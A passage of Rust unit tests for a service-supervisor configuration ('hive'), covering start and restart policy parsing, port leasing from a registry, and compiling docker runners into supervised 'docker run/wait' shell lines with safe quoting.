        hive.merge_import(child, "proj", false, None);
        let routes = hive.resolve().routes;
        assert_eq!(routes[0].service, "proj/app");
    }

    #[test]
    fn start_policy_reads_the_spellings_people_write_and_defaults_by_routability() {
        let routable = true;
        assert_eq!(
            StartPolicy::parse(Some("on-demand"), routable),
            StartPolicy::OnDemand
        );
        assert_eq!(
            StartPolicy::parse(Some(" On-Demand "), routable),
            StartPolicy::OnDemand
        );
        assert_eq!(
            StartPolicy::parse(Some("on_demand"), routable),
            StartPolicy::OnDemand
        );
        assert_eq!(
            StartPolicy::parse(Some("always"), routable),
            StartPolicy::Always
        );

        // Nothing said: the default, which is the whole of the policy for most services.
        assert_eq!(StartPolicy::parse(None, true), StartPolicy::OnDemand);
        assert_eq!(StartPolicy::parse(None, false), StartPolicy::Always);
        assert_eq!(StartPolicy::parse(Some("  "), true), StartPolicy::OnDemand);
        assert_eq!(StartPolicy::default(), StartPolicy::OnDemand);

        // A typo must not be what makes a service lazy: `always` is where an unreadable policy
        // lands, because a service that runs when it needn't is visible and one that is never
        // there is not.
        assert_eq!(
            StartPolicy::parse(Some("on demand"), true),
            StartPolicy::Always
        );
        assert_eq!(
            StartPolicy::parse(Some("nonsense"), true),
            StartPolicy::Always
        );
        assert_eq!(StartPolicy::Always.as_str(), "always");
        assert_eq!(StartPolicy::OnDemand.as_str(), "on-demand");
    }

    /// An unreadable window falls back to the default rather than to zero — a typo in `idle_stop`
    /// must not mean "stop this service immediately".
    #[test]
    fn a_window_that_cannot_be_read_falls_back_to_the_default() {
        let svc: ServiceSpec =
            serde_yaml_ng::from_str("start: on-demand\nidle_stop: soon\nstop_grace: ''\n")
                .expect("parse");
        assert_eq!(svc.idle_stop(), DEFAULT_IDLE_STOP);
        assert_eq!(svc.stop_grace(), DEFAULT_STOP_GRACE);
        assert_eq!(
            duration_or(Some("90s"), DEFAULT_IDLE_STOP),
            Duration::from_secs(90)
        );
        assert_eq!(
            duration_or(Some("120"), DEFAULT_IDLE_STOP),
            Duration::from_secs(120)
        );
    }

    #[test]
    fn restart_policy_parses_case_insensitively_with_on_failure_default() {
        assert_eq!(RestartPolicy::parse(Some("Always")), RestartPolicy::Always);
        assert_eq!(RestartPolicy::parse(Some(" no ")), RestartPolicy::Never);
        assert_eq!(
            RestartPolicy::parse(Some("on-failure")),
            RestartPolicy::OnFailure
        );
        assert_eq!(RestartPolicy::parse(None), RestartPolicy::OnFailure);
    }

    #[test]
    fn allocates_a_missing_port_from_the_manager_for_both_route_and_runner() {
        let mut hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  app:
    proxy: { host: app.adi }
    runner: { type: script, script: { run: adi-app } }
",
        )
        .unwrap();
        assert!(hive.resolve().routes.is_empty(), "no port yet -> no route");

        let registry = std::env::temp_dir().join(format!(
            "adi-hive-alloc-{}-{:?}/registry.json",
            std::process::id(),
            std::thread::current().id(),
        ));
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
        let manager = adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
            registry_path: registry.clone(),
            ..adi_ports_manager::Config::default()
        });

        let allocated = hive.allocate_missing_ports(&manager);
        assert_eq!(allocated.len(), 1);
        let (svc, port) = &allocated[0];
        assert_eq!(svc, "app");

        let routes = hive.resolve().routes;
        assert_eq!(routes.len(), 1);
        assert_eq!(routes[0].upstream.port(), *port);
        let runners = hive.runners(Path::new("/x"));
        assert!(
            runners[0]
                .env
                .contains(&("PORT".to_string(), port.to_string()))
        );

        assert!(hive.allocate_missing_ports(&manager).is_empty());
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
    }

    /// A lease that cannot be read is not a lease that was withdrawn. Left without its port, a
    /// service gets a different `RunnerSpec` and no route: the supervisor restarts a healthy
    /// process without `PORT`, and restarts it again once the registry answers.
    #[test]
    fn a_lease_that_cannot_be_read_keeps_the_port_the_service_had() {
        let dir = scratch("lease");
        let manager_at = |install: &str| {
            adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
                registry_path: dir.join(install).join("registry.json"),
                ..adi_ports_manager::Config::default()
            })
        };
        // Parsed afresh for every load, as a reload does: the hive never carries the port over.
        let parse = || -> Hive {
            serde_yaml_ng::from_str(
                "services:\n  app:\n    proxy: { host: app.adi }\n    runner: { type: script, script: { run: adi-app } }\n",
            )
            .unwrap()
        };
        let handed_over = |hive: &Hive| {
            (
                hive.runners_for(Path::new("/x"), false),
                hive.resolve().routes,
            )
        };
        let make_unreadable = |manager: &Ports| {
            let registry = &manager.config().registry_path;
            std::fs::create_dir_all(registry.parent().unwrap()).unwrap();
            std::fs::write(registry, b"{ not json").unwrap();
            assert!(
                manager.reserve("app", HTTP_PORT_KEY).is_err(),
                "the lease must really be unreadable for this to test anything"
            );
        };

        let manager = manager_at("mine");
        let mut hive = parse();
        let leased = hive.allocate_missing_ports(&manager);
        assert_eq!(leased.len(), 1);
        let before = handed_over(&hive);

        make_unreadable(&manager);
        // Remembered per registry: the same service name under another install's registry is a
        // different lease, and must not be handed this one's port.
        let other = manager_at("theirs");
        make_unreadable(&other);
        let warnings = warnings_during(|| {
            for _ in 0..3 {
                let mut reloaded = parse();
                assert_eq!(
                    reloaded.allocate_missing_ports(&manager),
                    leased,
                    "the port it was last leased, not no port at all"
                );
                assert_eq!(
                    handed_over(&reloaded),
                    before,
                    "nothing the supervisor or the proxy compares may move"
                );

                let mut elsewhere = parse();
                assert!(elsewhere.allocate_missing_ports(&other).is_empty());
                assert_eq!(elsewhere.services["app"].http_port(), None);
            }
        });
        assert_eq!(
            warnings.len(),
            2,
            "each failing lease is said once, not on every reload: {warnings:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolves_a_bash_backtick_port_command_written_unquoted() {
        let registry = std::env::temp_dir().join(format!(
            "adi-hive-cmd-{}-{:?}/registry.json",
            std::process::id(),
            std::thread::current().id(),
        ));
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
        let manager = adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
            registry_path: registry.clone(),
            ..adi_ports_manager::Config::default()
        });

        // The command is written UNQUOTED, in flow style, exactly as a project hive.yaml does:
        // `http: bash`ports-manager.get('demo/app')``. The preprocessor rewrites it to a valid
        // `datacommand:<hash>` placeholder; parsing then runs it on read, reserving the port
        // against the (overridden) registry.
        let raw = r"
services:
  app:
    proxy: { host: demo.adi, path: / }
    rollout: { recreate: { ports: { http: bash`ports-manager.get('demo/app')` } } }
";
        let (yaml, commands) = adi_ports_manager::preprocess(raw);
        let hive: Hive = adi_ports_manager::with_ports(manager.clone(), || {
            adi_ports_manager::with_commands(commands, || serde_yaml_ng::from_str(&yaml))
                .expect("preprocessed bash`…` command parses and resolves")
        });

        let port = manager
            .get("demo/app", "port")
            .expect("lookup")
            .expect("the command reserved a port on read");
        let routes = hive.resolve().routes;
        assert_eq!(routes.len(), 1);
        assert_eq!(routes[0].host, "demo.adi");
        assert_eq!(routes[0].upstream.port(), port);
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
    }

    #[test]
    fn takes_the_front_door_bind_port_from_the_manager_when_unset() {
        let registry = std::env::temp_dir().join(format!(
            "adi-hive-bind-{}-{:?}/registry.json",
            std::process::id(),
            std::thread::current().id(),
        ));
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
        let manager = adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
            registry_path: registry.clone(),
            ..adi_ports_manager::Config::default()
        });

        let mut hive = Hive::default();
        let port = hive
            .allocate_bind_port(&manager)
            .expect("allocated a bind port");
        assert_eq!(
            hive.resolve().binds,
            vec![SocketAddr::new(UPSTREAM_IP, port)]
        );
        assert_eq!(hive.allocate_bind_port(&manager), None);

        let mut explicit: Hive =
            serde_yaml_ng::from_str(r#"proxy: { bind: ["127.0.0.53:80"] }"#).unwrap();
        assert_eq!(explicit.allocate_bind_port(&manager), None);
        assert_eq!(
            explicit.resolve().binds,
            vec!["127.0.0.53:80".parse().unwrap()]
        );
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
    }

    #[test]
    fn a_runner_with_neither_script_nor_docker_is_skipped() {
        // A bare `type: docker` is *not* a docker runner — the runner kind is chosen by the
        // `script`/`docker` sub-block, and an unknown `type` key is ignored. With neither block
        // there is nothing to launch, so the service is skipped.
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  worker:
    runner:
      type: docker
    rollout: { recreate: { ports: { http: 8009 } } }
",
        )
        .unwrap();
        assert!(hive.runners(Path::new("/x")).is_empty());
    }

    #[test]
    fn docker_runner_compiles_to_a_supervised_docker_run() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  web:
    proxy: { host: web.adi }
    rollout: { recreate: { ports: { http: 8080 } } }
    restart: always
    environment: { static: { LOG_LEVEL: info } }
    runner:
      docker:
        image: nginx:1.27
        ports: { http: 80 }
        volumes: ['./site:/usr/share/nginx/html:ro', 'named:/cache']
        environment: { LOG_LEVEL: debug, EXTRA: '1' }
        pull: always
        args: ['--memory=512m']
        command: ['nginx', '-g', 'daemon off;']
",
        )
        .unwrap();

        let runners = hive.runners(Path::new("/srv/web"));
        assert_eq!(runners.len(), 1);
        let spec = &runners[0];
        assert_eq!(spec.name, "web");
        assert_eq!(spec.restart, RestartPolicy::Always);
        // The container is everything — no host-process env is threaded in.
        assert!(spec.env.is_empty());

        let run = &spec.run;
        // Attach to an existing container (start it, no restart); create it only if absent; then
        // `wait` so this stays the supervised foreground process. Never `--rm` / `rm -f`.
        assert!(
            run.starts_with(
                "if docker container inspect adi-web >/dev/null 2>&1; \
                 then docker start adi-web >/dev/null; \
                 else docker run -d --name adi-web"
            ),
            "got: {run}"
        );
        assert!(
            run.ends_with(r#"; code=$(docker wait adi-web) || exit $?; exit "${code:-1}""#),
            "got: {run}"
        );
        assert!(
            !run.contains("--rm"),
            "no --rm (persistent container): {run}"
        );
        assert!(run.contains("--pull always"), "got: {run}");
        // Leased host port 8080 → container 80, on loopback.
        assert!(run.contains("-p 127.0.0.1:8080:80"), "got: {run}");
        // Container gets the PORT convention pointing at the *container* port.
        assert!(run.contains("-e PORT=80"), "got: {run}");
        assert!(run.contains("-e PORT_HTTP=80"), "got: {run}");
        // The block's env overrides the service's static env of the same name.
        assert!(run.contains("-e LOG_LEVEL=debug"), "got: {run}");
        assert!(
            !run.contains("LOG_LEVEL=info"),
            "override should win: {run}"
        );
        assert!(run.contains("-e EXTRA=1"), "got: {run}");
        // Relative bind-mount host path resolved against base_dir; a named volume left alone.
        assert!(
            run.contains("-v /srv/web/site:/usr/share/nginx/html:ro"),
            "got: {run}"
        );
        assert!(run.contains("-v named:/cache"), "got: {run}");
        assert!(run.contains("--memory=512m"), "got: {run}");
        // Image, then the overriding command (with the space-bearing arg quoted), before the `wait`.
        assert!(
            run.contains(
                "nginx:1.27 nginx -g 'daemon off;'; fi || exit $?; code=$(docker wait adi-web)"
            ),
            "got: {run}"
        );
    }

    /// The supervisor sees a container only through this line. So a start that fails has to keep
    /// its error and never go on to `docker run`, and the line has to end with the container's own
    /// exit code, which `docker wait` prints and does not exit with.
    #[test]
    fn a_docker_runner_reports_a_failed_start_and_the_containers_own_exit_code() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  db:
    runner:
      docker: { image: 'postgres:17' }
",
        )
        .unwrap();

        assert_eq!(
            hive.runners(Path::new("/x"))[0].run,
            "if docker container inspect adi-db >/dev/null 2>&1; \
             then docker start adi-db >/dev/null; \
             else docker run -d --name adi-db postgres:17; fi || exit $?; \
             code=$(docker wait adi-db) || exit $?; exit \"${code:-1}\""
        );
    }

    #[test]
    fn docker_runner_gets_a_host_port_allocated_like_a_script() {
        // A proxied docker service with no declared http port has one leased, just as a script
        // runner would — so `ports: { http: ... }` has a host side to publish.
        let registry = std::env::temp_dir().join(format!(
            "adi-hive-docker-{}-{:?}/registry.json",
            std::process::id(),
            std::thread::current().id(),
        ));
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
        let manager = adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
            registry_path: registry.clone(),
            ..adi_ports_manager::Config::default()
        });

        let mut hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  api:
    proxy: { host: api.adi }
    runner:
      docker:
        image: my/api:latest
        ports: { http: 3000 }
",
        )
        .unwrap();
        let allocated = hive.allocate_missing_ports(&manager);
        assert_eq!(allocated.len(), 1, "one http port leased for the container");
        let host = allocated[0].1;

        let runners = hive.runners(Path::new("/x"));
        assert!(
            runners[0]
                .run
                .contains(&format!("-p 127.0.0.1:{host}:3000")),
            "got: {}",
            runners[0].run
        );
        let _ = std::fs::remove_dir_all(registry.parent().unwrap());
    }

    #[test]
    fn declaring_both_runner_kinds_is_refused() {
        // Ambiguous: a service with both a `script` and a `docker` runner is skipped (not started),
        // rather than silently picking one.
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  svc:
    runner:
      script: { run: 'echo hi' }
      docker: { image: busybox }
",
        )
        .unwrap();
        assert!(hive.runners(Path::new("/x")).is_empty());
    }

    #[test]
    fn container_name_sanitizes_and_can_be_overridden() {
        assert_eq!(container_name(None, "app"), "adi-app");
        assert_eq!(container_name(None, "proj/app"), "adi-proj-app");
        assert_eq!(container_name(Some("custom"), "proj/app"), "custom");
        assert_eq!(container_name(Some("  "), "app"), "adi-app");
    }

    #[test]
    fn resolve_volume_only_rewrites_relative_paths() {
        let base = Path::new("/base");
        assert_eq!(resolve_volume(base, "./data:/data"), "/base/data:/data");
        assert_eq!(resolve_volume(base, "sub/x:/x:ro"), "/base/sub/x:/x:ro");
        assert_eq!(resolve_volume(base, "/abs:/data"), "/abs:/data");
        assert_eq!(resolve_volume(base, "named:/data"), "named:/data");
        assert_eq!(resolve_volume(base, "no-target"), "no-target");
    }

    #[test]
    fn shell_quote_passes_safe_and_escapes_the_rest() {
        assert_eq!(shell_quote("nginx:1.27"), "nginx:1.27");
        assert_eq!(shell_quote("PORT=80"), "PORT=80");
        assert_eq!(shell_quote(""), "''");
        assert_eq!(shell_quote("daemon off;"), "'daemon off;'");
        assert_eq!(shell_quote("a'b"), r"'a'\''b'");
    }
}
